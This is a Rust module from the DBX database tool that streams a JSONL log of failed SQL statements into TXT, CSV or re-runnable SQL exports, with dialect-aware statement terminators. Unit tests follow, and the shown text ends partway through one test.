//! TXT/CSV/SQL derivation for the SQL file failure log (dbx#11619, dbx#16631).
//!
//! Execution writes the log as JSONL (see [`super::failure_log`]); both the file
//! export and the clipboard copy read it back through here, so what a user
//! copies can never drift from what they export.
//!
//! Derivation is **single-pass and synchronous**: a log can reach 200MB, so it is
//! streamed line by line straight into the destination and never buffered whole.
//! Callers on the async runtime must run this in `spawn_blocking`.
//!
//! Text is deliberately English (headers, column names, comments, footer). The
//! backend has no locale, and these files are handed to DBAs, SQL editors and
//! spreadsheets; the localized wording lives in the UI around the export button.

use std::collections::HashSet;
use std::fmt;
use std::io::{BufRead, BufReader, Write};
use std::path::Path;

use dbx_formats::csv_export::{push_formula_guard, write_csv_text_row, CsvQuoteMode};
use serde::Deserialize;

use crate::models::connection::DatabaseType;
use crate::sql::{SqlParsingOptions, SqlStatementSplitter};

use super::StreamingSqlFileSplitter;

/// Clipboard guard: pasting multiple megabytes of SQL into a clipboard is
/// already unhelpful, so anything larger must go through the file export.
pub const SQL_FILE_FAILURE_LOG_CLIPBOARD_MAX_BYTES: u64 = 5 * 1024 * 1024;

const UTF8_BOM: &[u8] = b"\xEF\xBB\xBF";
/// RFC4180 record separator. The shared `write_csv_text_row` helper only emits
/// the values, so the terminator is ours (the repo's result exports use LF, but
/// the failure log is spec'd as CRLF for spreadsheet tooling).
const CSV_RECORD_SEPARATOR: &[u8] = b"\r\n";
const CSV_COLUMNS: [&str; 5] = ["file", "statement_index", "error", "statement", "truncated"];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SqlFileFailureLogFormat {
    Txt,
    Csv,
    Sql,
}

impl SqlFileFailureLogFormat {
    pub fn extension(self) -> &'static str {
        match self {
            Self::Txt => "txt",
            Self::Csv => "csv",
            Self::Sql => "sql",
        }
    }

    /// Accepts the values used by the desktop command and the Web query string.
    pub fn parse(value: &str) -> Option<Self> {
        match value.trim().to_ascii_lowercase().as_str() {
            "txt" | "log" | "text" => Some(Self::Txt),
            "csv" => Some(Self::Csv),
            "sql" => Some(Self::Sql),
            _ => None,
        }
    }
}

/// Stable identity of one failure, used by "copy selected" to name a subset.
/// `statement_index` is the global counter the UI shows (`#644`), which is what
/// makes a selection survive a re-read of the log. Serializable because both the
/// desktop command and the Web route receive it from the frontend.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SqlFileFailureLogKey {
    pub file_index: usize,
    pub statement_index: usize,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct SqlFileFailureLogDeriveSummary {
    pub records: u64,
    pub bytes: u64,
    pub sql_truncated: u64,
    pub omitted_failures: u64,
    pub log_truncated: bool,
    /// False when the run never wrote its closing summary record (cancelled, or
    /// the app stopped): the derived text then says so rather than inventing
    /// counters.
    pub run_summary_present: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SqlFileFailureLogDeriveError {
    /// The requested text exceeds the caller's cap (clipboard path).
    TooLarge {
        limit: u64,
    },
    /// A complete line in the middle of the log is not valid JSON. Exporting a
    /// silently partial list would be worse than failing.
    Corrupt {
        line: usize,
    },
    Io(String),
}

impl fmt::Display for SqlFileFailureLogDeriveError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::TooLarge { limit } => write!(formatter, "Failure log text exceeds {limit} bytes"),
            Self::Corrupt { line } => write!(formatter, "Failure log line {line} is not valid JSON"),
            Self::Io(message) => write!(formatter, "Failure log read failed: {message}"),
        }
    }
}

pub type SqlFileFailureLogDeriveResult<T> = Result<T, SqlFileFailureLogDeriveError>;

/// Streams the derived text of `jsonl_path` into `destination`.
pub fn export_sql_file_failure_log(
    jsonl_path: &Path,
    destination: &Path,
    format: SqlFileFailureLogFormat,
    selection: Option<&HashSet<SqlFileFailureLogKey>>,
) -> SqlFileFailureLogDeriveResult<SqlFileFailureLogDeriveSummary> {
    let file =
        std::fs::File::create(destination).map_err(|error| SqlFileFailureLogDeriveError::Io(error.to_string()))?;
    let mut writer = std::io::BufWriter::new(file);
    let summary = derive_sql_file_failure_log(jsonl_path, &mut writer, format, selection, None)?;
    writer.flush().map_err(|error| SqlFileFailureLogDeriveError::Io(error.to_string()))?;
    Ok(summary)
}

/// Builds the text for the clipboard, refusing anything over `max_bytes`.
pub fn sql_file_failure_log_text(
    jsonl_path: &Path,
    format: SqlFileFailureLogFormat,
    selection: Option<&HashSet<SqlFileFailureLogKey>>,
    max_bytes: u64,
) -> SqlFileFailureLogDeriveResult<String> {
    let mut buffer: Vec<u8> = Vec::new();
    derive_sql_file_failure_log(jsonl_path, &mut buffer, format, selection, Some(max_bytes))?;
    let text = String::from_utf8(buffer).map_err(|error| SqlFileFailureLogDeriveError::Io(error.to_string()))?;
    Ok(text)
}

#[derive(Debug, Deserialize)]
#[serde(tag = "type")]
enum LogLine {
    #[serde(rename = "meta")]
    Meta(MetaLine),
    #[serde(rename = "failure")]
    Failure(FailureLine),
    #[serde(rename = "summary")]
    Summary(SummaryLine),
    /// Forward compatibility: a future record type must not break today's reader.
    #[serde(other)]
    Unknown,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
struct MetaLine {
    execution_id: String,
    connection_id: String,
    #[serde(default)]
    connection_name: Option<String>,
    #[serde(default, deserialize_with = "deserialize_optional_database_type")]
    database_type: Option<DatabaseType>,
    #[serde(default)]
    sql_compatibility_mode: Option<String>,
    database: String,
    #[serde(default)]
    schema: Option<String>,
    started_at_ms: i64,
    #[serde(default)]
    files: Vec<MetaFile>,
    max_statement_bytes: usize,
    max_total_bytes: u64,
}

#[derive(Debug, Default)]
struct SqlExportDialect {
    database_type: Option<DatabaseType>,
    compatibility_mode: Option<String>,
}

fn deserialize_optional_database_type<'de, D>(deserializer: D) -> Result<Option<DatabaseType>, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let value = Option::<serde_json::Value>::deserialize(deserializer)?;
    Ok(value.and_then(|value| serde_json::from_value(value).ok()))
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
struct MetaFile {
    index: usize,
    name: String,
    path: String,
    #[serde(default)]
    size_bytes: Option<u64>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
struct FailureLine {
    file_index: usize,
    #[serde(default)]
    file_name: Option<String>,
    file_statement_index: usize,
    statement_index: usize,
    sql: String,
    /// Present in logs written since the failure-log capture cap was raised;
    /// absent in older logs, which fall back to the captured text length.
    #[serde(default)]
    sql_bytes: Option<usize>,
    #[serde(default)]
    sql_truncated: bool,
    #[serde(default)]
    sql_compatibility_mode: Option<String>,
    error: String,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
struct SummaryLine {
    success_count: usize,
    failure_count: usize,
    affected_rows: u64,
    elapsed_ms: u64,
    finished_at_ms: Option<i64>,
    failed_statements_logged: u64,
    omitted_failures: u64,
    truncated_statements: u64,
    log_truncated: bool,
    cancelled: bool,
    log_status: String,
    #[serde(default)]
    log_status_reason: Option<String>,
}

/// Wraps every write so byte counting and the optional cap live in one place.
struct CountingWriter<'a> {
    destination: &'a mut dyn Write,
    bytes: u64,
    cap: Option<u64>,
}

impl CountingWriter<'_> {
    fn write_all(&mut self, bytes: &[u8]) -> SqlFileFailureLogDeriveResult<()> {
        if let Some(cap) = self.cap {
            if self.bytes + bytes.len() as u64 > cap {
                return Err(SqlFileFailureLogDeriveError::TooLarge { limit: cap });
            }
        }
        self.destination.write_all(bytes).map_err(|error| SqlFileFailureLogDeriveError::Io(error.to_string()))?;
        self.bytes += bytes.len() as u64;
        Ok(())
    }
}

fn derive_sql_file_failure_log(
    jsonl_path: &Path,
    destination: &mut dyn Write,
    format: SqlFileFailureLogFormat,
    selection: Option<&HashSet<SqlFileFailureLogKey>>,
    cap: Option<u64>,
) -> SqlFileFailureLogDeriveResult<SqlFileFailureLogDeriveSummary> {
    let file = std::fs::File::open(jsonl_path).map_err(|error| SqlFileFailureLogDeriveError::Io(error.to_string()))?;
    let mut reader = BufReader::new(file);
    let mut writer = CountingWriter { destination, bytes: 0, cap };
    let mut summary = SqlFileFailureLogDeriveSummary::default();
    let mut dialect = SqlExportDialect::default();

    if format == SqlFileFailureLogFormat::Csv {
        write_csv_header(&mut writer)?;
    }

    let mut buffer = String::new();
    let mut line_number = 0usize;
    loop {
        buffer.clear();
        let read =
            reader.read_line(&mut buffer).map_err(|error| SqlFileFailureLogDeriveError::Io(error.to_string()))?;
        if read == 0 {
            break;
        }
        line_number += 1;
        let text = buffer.trim_end_matches(['\n', '\r']);
        if text.trim().is_empty() {
            continue;
        }
        let parsed: LogLine = match serde_json::from_str(text) {
            Ok(parsed) => parsed,
            // A line with no terminator is the record the running execution is
            // still writing; it is the only line allowed to be unparsable.
            Err(_) if !buffer.ends_with('\n') => break,
            Err(_) => return Err(SqlFileFailureLogDeriveError::Corrupt { line: line_number }),
        };
        write_log_record(&mut writer, &mut summary, &mut dialect, parsed, format, selection)?;
    }

    if !summary.run_summary_present {
        match format {
            SqlFileFailureLogFormat::Txt => write_missing_run_summary_notice(&mut writer)?,
            SqlFileFailureLogFormat::Sql => write_sql_missing_run_summary_notice(&mut writer)?,
            SqlFileFailureLogFormat::Csv => {}
        }
    }
    summary.bytes = writer.bytes;
    Ok(summary)
}

fn write_csv_header(writer: &mut CountingWriter<'_>) -> SqlFileFailureLogDeriveResult<()> {
    writer.write_all(UTF8_BOM)?;
    let mut row = Vec::new();
    write_csv_text_row(&mut row, CSV_COLUMNS.map(str::to_string), CsvQuoteMode::Necessary)
        .map_err(SqlFileFailureLogDeriveError::Io)?;
    writer.write_all(&row)?;
    writer.write_all(CSV_RECORD_SEPARATOR)
}

fn write_missing_run_summary_notice(writer: &mut CountingWriter<'_>) -> SqlFileFailureLogDeriveResult<()> {
    writer.write_all(
        b"\n---\nRun summary: not recorded (the execution was cancelled or DBX stopped before it finished).\n",
    )
}

fn write_sql_missing_run_summary_notice(writer: &mut CountingWriter<'_>) -> SqlFileFailureLogDeriveResult<()> {
    writer
        .write_all(b"\n-- Run summary: not recorded (the execution was cancelled or DBX stopped before it finished).\n")
}

/// Applies one parsed log record: `meta` prints the TXT/SQL header, `failure`
/// prints a record (unless the caller selected a subset), `summary` closes the
/// TXT/SQL footer.
fn write_log_record(
    writer: &mut CountingWriter<'_>,
    summary: &mut SqlFileFailureLogDeriveSummary,
    dialect: &mut SqlExportDialect,
    record: LogLine,
    format: SqlFileFailureLogFormat,
    selection: Option<&HashSet<SqlFileFailureLogKey>>,
) -> SqlFileFailureLogDeriveResult<()> {
    match record {
        LogLine::Meta(meta) => {
            dialect.database_type = meta.database_type;
            dialect.compatibility_mode = meta.sql_compatibility_mode.clone();
            match format {
                SqlFileFailureLogFormat::Txt => write_txt_header(writer, &meta)?,
                SqlFileFailureLogFormat::Sql => write_sql_header(writer, &meta)?,
                SqlFileFailureLogFormat::Csv => {}
            }
        }
        LogLine::Failure(failure) => {
            if let Some(selection) = selection {
                let key =
                    SqlFileFailureLogKey { file_index: failure.file_index, statement_index: failure.statement_index };
                if !selection.contains(&key) {
                    return Ok(());
                }
            }
            if failure.sql_truncated {
                summary.sql_truncated += 1;
            }
            summary.records += 1;
            match format {
                SqlFileFailureLogFormat::Txt => write_txt_failure(writer, &failure)?,
                SqlFileFailureLogFormat::Csv => write_csv_failure(writer, &failure)?,
                SqlFileFailureLogFormat::Sql => write_sql_failure(writer, &failure, dialect)?,
            }
        }
        LogLine::Summary(run) => {
            summary.run_summary_present = true;
            summary.omitted_failures = run.omitted_failures;
            summary.log_truncated = run.log_truncated;
            match format {
                SqlFileFailureLogFormat::Txt => write_txt_footer(writer, &run)?,
                SqlFileFailureLogFormat::Sql => write_sql_footer(writer, &run)?,
                SqlFileFailureLogFormat::Csv => {}
            }
        }
        LogLine::Unknown => {}
    }
    Ok(())
}

fn write_txt_header(writer: &mut CountingWriter<'_>, meta: &MetaLine) -> SqlFileFailureLogDeriveResult<()> {
    let mut text = String::new();
    text.push_str("DBX SQL file execution failure log\n");
    text.push_str(&format!("execution: {}\n", meta.execution_id));
    match meta.connection_name.as_deref() {
        Some(name) => text.push_str(&format!("connection: {name} ({})\n", meta.connection_id)),
        None => text.push_str(&format!("connection: {}\n", meta.connection_id)),
    }
    match meta.schema.as_deref() {
        Some(schema) => text.push_str(&format!("database: {} / schema: {schema}\n", meta.database)),
        None => text.push_str(&format!("database: {}\n", meta.database)),
    }
    text.push_str(&format!("started: {}\n", format_timestamp(meta.started_at_ms)));
    text.push_str(&format!(
        "limits: statement text {} bytes captured per failure, log {} bytes (execution is never truncated)\n",
        meta.max_statement_bytes, meta.max_total_bytes
    ));
    text.push_str("files:\n");
    for file in &meta.files {
        match file.size_bytes {
            Some(size) => text.push_str(&format!("  [{}] {}  {}  {} bytes\n", file.index, file.name, file.path, size)),
            None => text.push_str(&format!("  [{}] {}  {}\n", file.index, file.name, file.path)),
        }
    }
    writer.write_all(text.as_bytes())
}

fn write_txt_failure(writer: &mut CountingWriter<'_>, failure: &FailureLine) -> SqlFileFailureLogDeriveResult<()> {
    let mut text = String::new();
    text.push_str("\n---\n");
    match failure.file_name.as_deref() {
        Some(name) => text.push_str(&format!(
            "#{}  {}  (statement #{} in file)\n",
            failure.statement_index, name, failure.file_statement_index
        )),
        None => text.push_str(&format!(
            "#{}  (statement #{} in file {})\n",
            failure.statement_index, failure.file_statement_index, failure.file_index
        )),
    }
    text.push_str(&failure.sql);
    if !failure.sql.ends_with('\n') {
        text.push('\n');
    }
    text.push_str(&format!("error: {}\n", failure.error));
    if failure.sql_truncated {
        // Make the scope unambiguous: only this log line is capped. DBX never
        // shortens the statement it sends to the database (#14455).
        match failure.sql_bytes {
            Some(total) if total > failure.sql.len() => text.push_str(&format!(
                "[statement text truncated for this failure log: captured {} of {total} bytes; \
                 the database received the complete statement]\n",
                failure.sql.len()
            )),
            _ => text.push_str(
                "[statement text truncated for this failure log only; the database received the complete statement]\n",
            ),
        }
    }
    writer.write_all(text.as_bytes())
}

fn write_csv_failure(writer: &mut CountingWriter<'_>, failure: &FailureLine) -> SqlFileFailureLogDeriveResult<()> {
    let file = failure.file_name.clone().unwrap_or_else(|| format!("file[{}]", failure.file_index));
    let values = [
        file,
        failure.statement_index.to_string(),
        neutralize_csv_formula_text(&failure.error),
        neutralize_csv_formula_text(&failure.sql),
        if failure.sql_truncated { "yes" } else { "no" }.to_string(),
    ];
    // Buffered per row: the shared helper quotes/escapes, while counting and the
    // clipboard cap stay in `CountingWriter`.
    let mut row = Vec::new();
    write_csv_text_row(&mut row, values, CsvQuoteMode::Necessary).map_err(SqlFileFailureLogDeriveError::Io)?;
    writer.write_all(&row)?;
    writer.write_all(CSV_RECORD_SEPARATOR)
}

/// The error and statement columns come from the imported dump file and the
/// server's failure text; the CSV targets spreadsheet tooling, so both get the
/// same formula neutralization as the result CSV export.
fn neutralize_csv_formula_text(value: &str) -> String {
    let mut guarded = String::new();
    push_formula_guard(&mut guarded, value);
    guarded.push_str(value);
    guarded
}

fn write_txt_footer(writer: &mut CountingWriter<'_>, run: &SummaryLine) -> SqlFileFailureLogDeriveResult<()> {
    let mut text = String::new();
    text.push_str("\n---\n");
    text.push_str(&format!(
        "Run summary: {} succeeded, {} failed, {} rows affected, {} ms\n",
        run.success_count, run.failure_count, run.affected_rows, run.elapsed_ms
    ));
    if let Some(finished_at_ms) = run.finished_at_ms {
        text.push_str(&format!("finished: {}\n", format_timestamp(finished_at_ms)));
    }
    text.push_str(&format!("failures logged: {}\n", run.failed_statements_logged));
    if run.omitted_failures > 0 || run.truncated_statements > 0 || run.log_truncated {
        text.push_str(&format!(
            "truncation: {} statement(s) logged with truncated text, {} failure(s) not logged, log truncated: {}\n",
            run.truncated_statements,
            run.omitted_failures,
            if run.log_truncated { "yes" } else { "no" }
        ));
    }
    text.push_str(&format!(
        "log status: {}{}\n",
        run.log_status,
        run.log_status_reason.as_deref().map(|reason| format!(" ({reason})")).unwrap_or_default()
    ));
    if run.cancelled {
        text.push_str("the execution was cancelled\n");
    }
    writer.write_all(text.as_bytes())
}

fn write_sql_header(writer: &mut CountingWriter<'_>, meta: &MetaLine) -> SqlFileFailureLogDeriveResult<()> {
    let mut text = String::new();
    text.push_str("-- DBX SQL file execution failed statements\n");
    push_sql_comment_lines(&mut text, "Execution: ", &meta.execution_id);
    match meta.connection_name.as_deref() {
        Some(name) => push_sql_comment_lines(&mut text, "Connection: ", &format!("{name} ({})", meta.connection_id)),
        None => push_sql_comment_lines(&mut text, "Connection: ", &meta.connection_id),
    }
    if let Some(database_type) = meta.database_type {
        match meta.sql_compatibility_mode.as_deref() {
            Some(mode) => {
                push_sql_comment_lines(&mut text, "Dialect: ", &format!("{} ({mode})", database_type.as_str()))
            }
            None => push_sql_comment_lines(&mut text, "Dialect: ", database_type.as_str()),
        }
    }
    match meta.schema.as_deref() {
        Some(schema) => {
            push_sql_comment_lines(&mut text, "Database: ", &format!("{} / Schema: {schema}", meta.database))
        }
        None => push_sql_comment_lines(&mut text, "Database: ", &meta.database),
    }
    text.push_str(&format!("-- Started: {}\n", format_timestamp(meta.started_at_ms)));
    if !meta.files.is_empty() {
        text.push_str("-- Files:\n");
        for file in &meta.files {
            let entry = match file.size_bytes {
                Some(size) => format!("  [{}] {} ({}, {} bytes)", file.index, file.name, file.path, size),
                None => format!("  [{}] {} ({})", file.index, file.name, file.path),
            };
            push_sql_comment_lines(&mut text, "", &entry);
        }
    }
    writer.write_all(text.as_bytes())
}

fn write_sql_failure(
    writer: &mut CountingWriter<'_>,
    failure: &FailureLine,
    dialect: &SqlExportDialect,
) -> SqlFileFailureLogDeriveResult<()> {
    let mut text = String::new();
    text.push('\n');
    let heading = match failure.file_name.as_deref() {
        Some(name) if failure.file_statement_index == failure.statement_index => {
            format!("Statement #{} ({name})", failure.statement_index)
        }
        Some(name) => {
            format!(
                "Statement #{} ({name}, statement #{} in file)",
                failure.statement_index, failure.file_statement_index
            )
        }
        None if failure.file_statement_index == failure.statement_index => {
            format!("Statement #{} (file {})", failure.statement_index, failure.file_index)
        }
        None => format!(
            "Statement #{} (file {}, statement #{} in file)",
            failure.statement_index, failure.file_index, failure.file_statement_index
        ),
    };
    push_sql_comment_lines(&mut text, "", &heading);
    push_sql_comment_lines(&mut text, "Error: ", &failure.error);

    if failure.sql_truncated {
        // A truncated log capture can stop mid-string or mid-expression; emit it
        // commented out with an explicit note so later statements remain valid SQL.
        match failure.sql_bytes {
            Some(total) if total > failure.sql.len() => text.push_str(&format!(
                "-- NOTE: Statement text was truncated in the failure log (captured {} of {total} bytes; \
                 the database received the complete statement).\n",
                failure.sql.len()
            )),
            _ => text.push_str(
                "-- NOTE: Statement text was truncated in the failure log only; \
                 the database received the complete statement.\n",
            ),
        }
        text.push_str(
            "-- NOTE: Commented out below to keep this SQL file valid; recover the complete statement \
             from the original SQL file before re-executing.\n",
        );
        push_sql_comment_lines(&mut text, "", failure.sql.trim_end());
    } else {
        let body = failure.sql.trim_end();
        if !body.is_empty() {
            let compatibility_mode =
                failure.sql_compatibility_mode.as_deref().or(dialect.compatibility_mode.as_deref());
            append_dialect_terminated_sql(&mut text, body, dialect.database_type, compatibility_mode);
        }
    }
    writer.write_all(text.as_bytes())
}

fn write_sql_footer(writer: &mut CountingWriter<'_>, run: &SummaryLine) -> SqlFileFailureLogDeriveResult<()> {
    let mut text = String::new();
    text.push('\n');
    text.push_str(&format!(
        "-- Run summary: {} succeeded, {} failed, {} rows affected, {} ms\n",
        run.success_count, run.failure_count, run.affected_rows, run.elapsed_ms
    ));
    if let Some(finished_at_ms) = run.finished_at_ms {
        text.push_str(&format!("-- Finished: {}\n", format_timestamp(finished_at_ms)));
    }
    text.push_str(&format!("-- Failures logged: {}\n", run.failed_statements_logged));
    if run.omitted_failures > 0 || run.truncated_statements > 0 || run.log_truncated {
        text.push_str(&format!(
            "-- NOTE: {} statement(s) logged with truncated text, {} failure(s) not logged, log truncated: {}\n",
            run.truncated_statements,
            run.omitted_failures,
            if run.log_truncated { "yes" } else { "no" }
        ));
    }
    let status_text = match run.log_status_reason.as_deref() {
        Some(reason) => format!("{} ({reason})", run.log_status),
        None => run.log_status.clone(),
    };
    push_sql_comment_lines(&mut text, "Log status: ", &status_text);
    if run.cancelled {
        text.push_str("-- NOTE: The execution was cancelled.\n");
    }
    writer.write_all(text.as_bytes())
}

/// Prefixes every line of `text` with `-- ` so multi-line errors or metadata
/// (including bare `\r` line endings) can never break out of SQL comments.
fn push_sql_comment_lines(out: &mut String, first_prefix: &str, text: &str) {
    let lines = split_comment_lines(text);
    for (index, line) in lines.iter().enumerate() {
        if index == 0 {
            if line.is_empty() {
                let trimmed = first_prefix.trim_end();
                if trimmed.is_empty() {
                    out.push_str("--\n");
                } else {
                    out.push_str("-- ");
                    out.push_str(trimmed);
                    out.push('\n');
                }
            } else {
                out.push_str("-- ");
                out.push_str(first_prefix);
                out.push_str(line);
                out.push('\n');
            }
        } else if line.is_empty() {
            out.push_str("--\n");
        } else {
            out.push_str("-- ");
            out.push_str(line);
            out.push('\n');
        }
    }
}

fn split_comment_lines(text: &str) -> Vec<&str> {
    let bytes = text.as_bytes();
    let mut lines = Vec::new();
    let mut start = 0usize;
    let mut index = 0usize;
    while index < bytes.len() {
        match bytes[index] {
            b'\r' => {
                lines.push(&text[start..index]);
                index += if index + 1 < bytes.len() && bytes[index + 1] == b'\n' { 2 } else { 1 };
                start = index;
            }
            b'\n' => {
                lines.push(&text[start..index]);
                index += 1;
                start = index;
            }
            _ => index += 1,
        }
    }
    if start < bytes.len() || lines.is_empty() {
        lines.push(&text[start..]);
    }
    lines
}

/// Appends one failed SQL statement together with the boundary delimiter that
/// DBX's dialect SQL file splitter (and native tools such as SSMS / SQL*Plus /
/// mysql) expect when re-running the exported `.sql` file.
fn append_dialect_terminated_sql(
    out: &mut String,
    body: &str,
    database_type: Option<DatabaseType>,
    compatibility_mode: Option<&str>,
) {
    let options = database_type
        .map(|db_type| SqlParsingOptions::for_database_type_and_compatibility(db_type, compatibility_mode))
        .unwrap_or_default();

    if database_type == Some(DatabaseType::SqlServer) {
        append_sqlserver_batch(out, body, options);
        return;
    }

    append_statement_splitter_sql(out, body, options);
}

fn append_sqlserver_batch(out: &mut String, body: &str, options: SqlParsingOptions) {
    let mut splitter = StreamingSqlFileSplitter::new(Some(DatabaseType::SqlServer), options, false);
    let _ = splitter.push_chunk(body);
    let _ = splitter.push_chunk("\n");
    if let Some(reason) = splitter.incomplete_tail_reason() {
        write_unterminated_sql_fallback(out, body, reason);
        return;
    }
    if splitter.is_at_file_directive_boundary() {
        // Already ended with a standalone `GO` separator (or contains only comments).
        out.push_str(body);
        out.push('\n');
        return;
    }
    let _ = splitter.push_chunk("GO\n");
    debug_assert!(splitter.is_at_file_directive_boundary());
    out.push_str(body);
    out.push_str("\nGO\n");
}

fn append_statement_splitter_sql(out: &mut String, body: &str, options: SqlParsingOptions) {
    let mut splitter = SqlStatementSplitter::with_options(options);
    let _ = splitter.push_chunk(body);
    if let Some(reason) = splitter.incomplete_tail_reason() {
        write_unterminated_sql_fallback(out, body, reason);
        return;
    }

    if options.requires_slash_block_terminator(body) {
        if body.lines().last().is_some_and(|line| line.trim() == "/") {
            if probe_clean_statement_split(body, "\n", options) {
                out.push_str(body);
                out.push('\n');
                return;
            }
        } else if probe_clean_statement_split(body, "\n/\n", options) {
            out.push_str(body);
            out.push_str("\n/\n");
            return;
        }
    }

    if options.requires_mysql_delimiter_wrapper(body) {
        if let Some(wrapped) = wrap_with_custom_delimiter(body, options) {
            out.push_str(&wrapped);
            return;
        }
    }

    if splitter.is_in_line_comment() {
        let _ = splitter.push_chunk("\n");
        if splitter.is_at_file_directive_boundary() {
            out.push_str(body);
            out.push('\n');
            return;
        }
        let _ = splitter.push_chunk(";\n");
        if splitter.is_at_file_directive_boundary() {
            out.push_str(body);
            out.push_str("\n;\n");
            return;
        }
    } else if splitter.is_at_file_directive_boundary() {
        out.push_str(body);
        out.push('\n');
        return;
    } else {
        let _ = splitter.push_chunk(";\n");
        if splitter.is_at_file_directive_boundary() {
            out.push_str(body);
            out.push_str(";\n");
            return;
        }
        // Retry with `;` on a new line when the trailing token absorbs an
        // inline semicolon (e.g. an XML entity suffix like `&gt`).
        if probe_clean_statement_split(body, "\n;\n", options) {
            out.push_str(body);
            out.push_str("\n;\n");
            return;
        }
    }

    if options.supports_slash_line_block_delimiter() && probe_clean_statement_split(body, "\n/\n", options) {
        out.push_str(body);
        out.push_str("\n/\n");
        return;
    }
    if options.supports_custom_delimiter_commands() {
        if let Some(wrapped) = wrap_with_custom_delimiter(body, options) {
            out.push_str(&wrapped);
            return;
        }
    }

    write_unterminated_sql_fallback(out, body, "incomplete block or statement");
}

fn probe_clean_statement_split(body: &str, suffix: &str, options: SqlParsingOptions) -> bool {
    let mut splitter = SqlStatementSplitter::with_options(options);
    let _ = splitter.push_chunk(body);
    let _ = splitter.push_chunk(suffix);
    splitter.incomplete_tail_reason().is_none() && splitter.is_at_file_directive_boundary()
}

fn wrap_with_custom_delimiter(body: &str, options: SqlParsingOptions) -> Option<String> {
    const CANDIDATES: [&str; 6] = [";;", ";;;", "//", "///", "$$", "$$$"];
    for delimiter in CANDIDATES {
        if body.contains(delimiter) {
            continue;
        }
        let wrapped = format!("DELIMITER {delimiter}\n{body}\n{delimiter}\nDELIMITER ;\n");
        let mut splitter = SqlStatementSplitter::with_options(options);
        let emitted = splitter.push_chunk(&wrapped);
        if emitted.len() == 1 && splitter.incomplete_tail_reason().is_none() && splitter.is_at_file_directive_boundary()
        {
            return Some(wrapped);
        }
    }
    None
}

fn write_unterminated_sql_fallback(out: &mut String, body: &str, reason: &str) {
    push_sql_comment_lines(
        out,
        "NOTE: ",
        &format!("Statement ends inside an {reason}; commented out below so later statements remain valid SQL."),
    );
    push_sql_comment_lines(out, "", body);
}

fn format_timestamp(timestamp_ms: i64) -> String {
    match chrono::DateTime::from_timestamp_millis(timestamp_ms) {
        Some(value) => value.format("%Y-%m-%d %H:%M:%S UTC").to_string(),
        None => timestamp_ms.to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write_log(dir: &Path, body: &str) -> std::path::PathBuf {
        let path = dir.join("exec-1.jsonl");
        std::fs::write(&path, body).unwrap();
        path
    }

    fn meta_line() -> String {
        serde_json::json!({
            "type": "meta",
            "executionId": "exec-1",
            "connectionId": "conn-1",
            "connectionName": "MySQL",
            "database": "shop",
            "startedAtMs": 1_760_000_000_000_i64,
            "files": [{ "index": 0, "name": "a.sql", "path": "/tmp/a.sql", "sizeBytes": 10 }],
            "maxStatementBytes": 262_144,
            "maxTotalBytes": 209_715_200_u64
        })
        .to_string()
    }

    fn failure_line(statement_index: usize, sql: &str, error: &str) -> String {
        serde_json::json!({
            "type": "failure",
            "fileIndex": 0,
            "fileName": "a.sql",
            "fileStatementIndex": statement_index,
            "statementIndex": statement_index,
            "sql": sql,
            "sqlTruncated": false,
            "error": error,
            "recordedAtMs": 1_760_000_000_100_i64
        })
        .to_string()
    }

    fn summary_line(omitted: u64, truncated: u64, log_truncated: bool) -> String {
        serde_json::json!({
            "type": "summary",
            "successCount": 6,
            "failureCount": 2,
            "affectedRows": 4,
            "elapsedMs": 1200,
            "failedStatementsLogged": 2,
            "omittedFailures": omitted,
            "truncatedStatements": truncated,
            "logTruncated": log_truncated,
            "cancelled": false,
            "logStatus": "available",
            "finishedAtMs": 1_760_000_002_400_i64
        })
        .to_string()
    }

    fn derive_text(path: &Path, format: SqlFileFailureLogFormat) -> String {
        sql_file_failure_log_text(path, format, None, SQL_FILE_FAILURE_LOG_CLIPBOARD_MAX_BYTES).unwrap()
    }

    #[test]
    fn txt_export_renders_meta_failures_and_run_summary() {
        let dir = tempfile::tempdir().unwrap();
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n",
                meta_line(),
                failure_line(644, "INSERT INTO t VALUES (1);", "ORA-12899: value too large"),
                failure_line(645, "INSERT INTO t VALUES (2);", "ORA-12899: value too large"),
                summary_line(0, 0, false)
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Txt);

        assert!(text.contains("DBX SQL file execution failure log"));
        assert!(text.contains("connection: MySQL (conn-1)"));
        assert!(text.contains("database: shop"));
        assert!(text.lines().any(|line| line == "started: 2025-10-09 08:53:20 UTC"));
        assert!(text.contains("[0] a.sql  /tmp/a.sql  10 bytes"));
        assert!(text.contains("#644  a.sql  (statement #644 in file)"));
        assert!(text.contains("INSERT INTO t VALUES (1);"));
        assert!(text.contains("error: ORA-12899: value too large"));
        assert!(text.contains("Run summary: 6 succeeded, 2 failed, 4 rows affected, 1200 ms"));
        assert!(text.lines().any(|line| line == "finished: 2025-10-09 08:53:22 UTC"));
        assert!(!text.contains("truncation:"));
    }

    #[test]
    fn txt_export_calls_out_log_only_truncation_and_original_size() {
        let dir = tempfile::tempdir().unwrap();
        let truncated = serde_json::json!({
            "type": "failure",
            "fileIndex": 0,
            "fileName": "a.sql",
            "fileStatementIndex": 735,
            "statementIndex": 735,
            "sql": "INSERT INTO t VALUES ('x')",
            "sqlBytes": 1_700_000,
            "sqlTruncated": true,
            "error": "ERROR 1064 (42000)",
            "recordedAtMs": 1_760_000_000_100_i64
        })
        .to_string();
        let log = write_log(dir.path(), &format!("{}\n{}\n{}\n", meta_line(), truncated, summary_line(0, 1, false)));

        let text = derive_text(&log, SqlFileFailureLogFormat::Txt);

        // The header and the entry both say the cap applies to the log only, so
        // "truncated" can never be mistaken for a truncated execution (#14455).
        assert!(text.contains("captured per failure"));
        assert!(text.contains("execution is never truncated"));
